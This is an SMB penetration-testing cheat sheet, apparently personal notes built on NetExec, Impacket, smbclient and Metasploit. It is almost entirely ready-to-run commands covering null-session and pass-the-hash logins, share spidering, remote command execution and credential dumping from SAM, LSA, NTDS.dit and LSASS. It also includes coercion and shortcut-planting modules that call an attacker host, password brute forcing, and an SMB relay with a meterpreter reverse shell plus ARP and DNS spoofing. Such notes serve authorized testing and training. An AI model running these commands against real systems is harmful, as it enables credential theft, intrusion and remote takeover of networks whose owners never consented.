# SMB

Reference: [SMB Enumeration Cheatsheet - 0xdf](https://0xdf.gitlab.io/cheatsheets/smb-enum)

SMB normally listens on TCP 445. The primary goal is usually the file system: find readable data, writable locations, and clues for the next step. User enumeration and missing patches are secondary checks.

## Checklist

When TCP 445 is open:

1. Enumerate the host and note the hostname, domain, OS build, SMB signing state, and SMBv1 state.
2. List shares with valid credentials, guest, and null authentication.
3. Browse each readable share and look for files, scripts, backups, and configuration data.
4. Spider shares at scale and search file names and contents.
5. Enumerate users and groups through RID cycling or SAMR.
6. Check for SMB vulnerabilities on older or unpatched systems.

## Tools

| Tool | Use |
|---|---|
| `nxc` / `netexec` | Host, share, user, session, module, and credential operations |
| `smbclient` | Interactive share browsing and file transfer |
| `manspider` | Search large shares by filename, extension, and content |
| Impacket | `impacket-smbclient`, `impacket-lookupsid`, and `impacket-samrdump` |
| `nmap` | Service detection and SMB vulnerability scripts |
| `smbmap`, `enum4linux-ng` | Alternative share and host enumeration |

Tool setup:

```bash
pipx install git+https://github.com/Pennyw0rth/NetExec
sudo apt install smbclient nmap
pipx install impacket
docker run --rm -it blacklanternsecurity/manspider
```

## NetExec Authentication

Null session:

```bash
nxc smb <TARGET_IP> -u '' -p ''
```

Guest account:

```bash
nxc smb <TARGET_IP> -u 'guest' -p ''
nxc smb <TARGET_IP> -u 'guest' -p '<INVALID_PASSWORD>'
```

Password authentication:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --local-auth
```

Pass-the-Hash:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<LM_HASH>:<NT_HASH>'
```

Kerberos:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -k
```

Credential files:

```bash
nxc smb <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE>
nxc smb <TARGET_IP> -u <USERS_FILE> -H <HASHES_FILE>
```

Try more than one authentication path before concluding that SMB is inaccessible:

* No credentials
* Guest or a bad username with a blank password
* Valid domain or local credentials
* Kerberos where NTLM authentication is disabled

## Host and Share Enumeration

```bash
nxc smb <TARGET_IP>
nxc smb <TARGET_IP> --shares
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares
nxc smb <TARGET_IP> -u 'guest' -p '' --shares
nxc smb <TARGET_IP> -u 'guest' -p '<INVALID_PASSWORD>' --shares
nxc smb <TARGET_IP> --shares -u '<INVALID_USER>' -p '<INVALID_PASSWORD>'
smbclient -N -L //<TARGET_IP>
smbclient -L //<TARGET_IP> -U '<USERNAME>'
echo exit | smbclient -L //<TARGET_IP>
```

Alternative share enumeration:

```bash
smbmap -H <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
enum4linux-ng -A <TARGET_IP>
```

The basic `nxc smb` banner usually shows the hostname, domain, Windows build, whether signing is required, and whether SMBv1 is enabled.

### Users, Groups, and Sessions

```bash
# Users
nxc smb <TARGET_IP> -u '' -p '' --users
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --users

# Groups
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --groups
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --local-groups

# Sessions and logged-on users
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sessions
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --loggedon-users

# Password policy
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --pass-pol
```

Comprehensive enumeration:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --shares --users --groups --local-groups \
  --loggedon-users --sessions --rid-brute --pass-pol
```

SMB signing detection:

```bash
nxc smb <TARGET_IP> --gen-relay-list <RELAY_TARGETS_FILE>
nxc smb <TARGET_CIDR> --gen-relay-list <RELAY_TARGETS_FILE>
```

## Browse Shares

```bash
smbclient //<TARGET_IP>/<SHARE> -N
smbclient //<TARGET_IP>/<SHARE> -U '<USERNAME>' '<PASSWORD>'
```

Inside `smbclient`:

```text
cd <DIR>
ls
get <FILE>
recurse on
mget *
```

## NetExec File Operations

Download a file:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --get-file '<REMOTE_PATH>' '<LOCAL_PATH>' --share '<SHARE>'
```

Upload a file:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --put-file '<LOCAL_PATH>' '<REMOTE_PATH>' --share '<SHARE>'
```

## Spider Shares

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o DOWNLOAD_FLAG=True

manspider --threads 256 <TARGET_CIDR> -u '<USERNAME>' -p '<PASSWORD>'
```

`spider_plus` records share-file metadata, including paths, timestamps, and sizes. `manspider` searches large shares for filenames and content, including PDFs and Office documents.

Inspect the collected metadata:

```bash
cat /tmp/nxc_spider_plus/<TARGET_IP>.json
```

Filter spider results:

```bash
# Exclude administrative shares
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o EXCLUDE_DIR=IPC$,ADMIN$

# Search for specific extensions
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o EXTENSIONS=xlsx,docx,pdf
```

## Kerberos Authentication

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -k
impacket-smbclient '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_HOST>' -k -no-pass
```

Inside the Impacket client, use `shares`, `use <SHARE>`, and `ls`.

## User and Object Enumeration

RID cycling:

```bash
impacket-lookupsid 'guest@<TARGET_IP>' -no-pass
nxc smb <TARGET_IP> -u 'guest' -p '' --rid-brute
```

SAM remote interface:

```bash
impacket-samrdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
```

Manual RPC lookup:

```bash
rpcclient <TARGET_IP> -U 'guest%'
```

At the `rpcclient` prompt:

```text
lookupnames <USERNAME>
lookupsids <SID>
```

## Command Execution

Execute a command:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'ipconfig /all'
```

Execute PowerShell:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -X 'Get-Process'
```

## Credential Harvesting

### Local Credential Extraction

SAM database:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam
```

LSA secrets:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --lsa
```

DPAPI credentials:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --dpapi
```

Combined extraction:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam --lsa --dpapi
```

### Domain Credential Extraction

NTDS.dit extraction:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds --user '<USERNAME>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M ntdsutil
```

LSASS process memory:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M nanodump
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M handlekatz
```

### LAPS

Read LAPS passwords with an account that has the required AD permissions:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M laps
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
```

See [LDAP](ldap.md#netexec-ldap) for more directory-side LAPS checks.

### GPP Passwords and AutoLogin

Microsoft patched the GPP credential issue in 2014, but upgraded environments may still contain legacy XML in SYSVOL.

```bash
# Encrypted passwords in GPP XML files
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password

# AutoLogon credentials stored through GPP
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_autologin
```

Both modules only need standard domain user credentials and are worth running on every internal assessment.

### Cloud Credentials

Microsoft Online Services account:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M msol
```

## Vulnerability Scanning

### Common Active Directory Vulnerabilities

ZeroLogon, CVE-2020-1472:

```bash
nxc smb <DC_IP> -u '' -p '' -M zerologon
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M zerologon
```

The module checks the vulnerable condition without completing the attack. Run the unauthenticated check early.

PetitPotam:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M petitpotam
```

noPac, CVE-2021-42278 and CVE-2021-42287:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M nopac
```

PrintNightmare, CVE-2021-1675:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M printnightmare
```

### Coercion Checks

Test multiple coercion techniques:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M coerce_plus

nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M coerce_plus \
  -o LISTENER=<ATTACKER_IP>
```

A host that coerces authentication is a relay candidate. Pair it with the appropriate listener and relay tooling only within the authorized scope.

Individual checks:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M petitpotam
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M dfscoerce
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M printerbug
```

## Advanced Modules

### WebDAV Detection

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
nxc smb <TARGET_CIDR> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
```

### Endpoint Protection Enumeration

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av \
  -o SHOWALL=true
```

### Veeam Credential Extraction

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M veeam
```

### UNC Path Injection

Create shortcuts:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M slinky \
  -o SERVER=<ATTACKER_IP> NAME=document.lnk
```

Clean up shortcuts:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M slinky \
  -o CLEANUP=True
```

### SMB Share Analysis

Enumerate interesting files:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o DOWNLOAD_FLAG=True
```

Search for specific extensions:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o EXTENSIONS=xlsx,docx,pdf
```

## Registry and WMI

Read a registry key:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M reg \
  -o KEY=<REGISTRY_PATH>
```

Write a registry value:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M reg \
  -o KEY=<REGISTRY_PATH> VALUE=<DATA> TYPE=<TYPE>
```

Execute a WMI command:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M wmi_exec \
  -o COMMAND='whoami'
```

## Nmap Vulnerability Checks

```bash
nmap --script smb-vuln* -p 139,445 <TARGET_IP>
```

SMB vulnerabilities are less common than misconfigurations, but older systems are worth checking for MS06-025, MS08-067, and MS17-010.

## Samba

`smbclient` also works against Samba shares on Linux hosts. Use service detection to identify the Samba version and check for known issues:

```bash
nmap -sCV -p 139,445 <TARGET_IP>
```

If the version is not clear from the scan, capture a null-session negotiation with `tcpdump` while running `smbclient -L <TARGET_IP>`, then inspect the SMB packet capture.

## SMB / CIFS Versions

| Version | Supported | Features |
| :--- | :--- | :--- |
| **CIFS** | Windows NT 4.0 | NetBIOS interface (TCP 137, 138, 139) |
| **SMB 1.0** | Windows 2000 | Direct TCP (445) |
| **SMB 2.0** | Vista / Server 2008 | Performance upgrades, improved message signing, caching |
| **SMB 2.1** | Win 7 / Server 2008 R2 | Locking mechanisms |
| **SMB 3.0** | Win 8 / Server 2012 | Multichannel, end-to-end encryption, remote storage |
| **SMB 3.1.1** | Win 10 / Server 2016 | Integrity checking, AES-128 encryption |

## Additional Enumeration & Access

### `smbclient` & `smbget`

```bash
smbclient -N -L //<TARGET_IP>
smbclient //<TARGET_IP>/<SHARE>
smbget -R smb://<TARGET_IP>/anonymous
```

### `smbmap`

```bash
smbmap -H <TARGET_IP>
smbmap -u '<USERNAME>' -p '<PASSWORD>' -H <TARGET_IP>
smbmap -u '<USERNAME>' -p '<LM_HASH>:<NT_HASH>' -H <TARGET_IP>
smbmap -R -u '<USERNAME>' -p '<PASSWORD>' -H <TARGET_IP>
smbmap -H <TARGET_IP> -r --depth 10 -A Groups.xml
```

### NetExec (`nxc`)

```bash
nxc smb <TARGET_IP> -u '' -p '' --shares
nxc smb <TARGET_IP> -u 'guest' -p '' --shares
nxc smb <TARGET_IP> -u '' -p '' --rid-brute
nxc smb <TARGETS_FILE> -u '<USERNAME>' -H '<NT_HASH>' --local-auth
```

### Windows `net view` / `net use`

```cmd
net view <TARGET_IP>
net use D: \\<TARGET_IP>\Documents
net use K: \\<TARGET_IP>\K$
dir D:
```

### `enum4linux` & `enum4linux-ng`

```bash
enum4linux -a <TARGET_IP>
./enum4linux-ng.py <TARGET_IP> -A
```

### Nmap SMB Scripts

```bash
nmap -p 445 --script smb-protocols,smb-security-mode <TARGET_IP>
nmap -p 445 --script smb-os-discovery,smb-enum-shares,smb-enum-users <TARGET_IP>
nmap -p 445 --script smb-enum-sessions,smb-server-stats,smb-enum-domains,smb-enum-groups,smb-enum-services,smb-ls --script-args smbusername='<USERNAME>',smbpassword='<PASSWORD>' <TARGET_IP>
```

### `rpcclient` & `impacket-samrdump`

```bash
rpcclient -U "" -N <TARGET_IP>
# Inside rpcclient: srvinfo, enumdomains, querydominfo, netshareenumall, netsharegetinfo <share>, enumdomusers, queryuser <RID>, querygroup <RID>

# RID brute-force loop
for i in $(seq 500 1100); do rpcclient -N -U "" <TARGET_IP> -c "queryuser 0x$(printf '%x\n' $i)" | grep "User Name\|user_rid\|group_rid" && echo ""; done

impacket-samrdump <TARGET_IP>
```

### Hydra & Metasploit

```bash
hydra -L common_users.txt -P unix_passwords.txt smb://<TARGET_IP>
```

- `auxiliary/scanner/smb/smb_version`
- `auxiliary/scanner/smb/smb_login` (supports `PASS_FILE` with NTLM hashes & `CreateSession true`)
- `exploit/linux/samba/is_known_pipename` (SambaCry CVE-2017-7494: Samba 3.5.0–4.4.14, 4.5.0–4.5.10, 4.6.0–4.6.4 with writable share)
- `exploit/multi/samba/usermap_script` (Samba 3.0.20)
- `exploit/windows/smb/psexec`

### SMB Relay Attack (`smb_relay` + `dnsspoof` + `arpspoof`)

```bash
# 1. Metasploit SMB Relay
use exploit/windows/smb/smb_relay
set SRVHOST <ATTACKER_IP>
set SMBHOST <TARGET_IP>
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <ATTACKER_IP>
exploit

# 2. DNS Spoof
echo "<ATTACKER_IP> *.sportsfoo.com" > dns
dnsspoof -i eth1 -f dns

# 3. ARP Spoof
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth1 -t <VICTIM_IP> <GATEWAY_IP>
arpspoof -i eth1 -t <GATEWAY_IP> <VICTIM_IP>
```
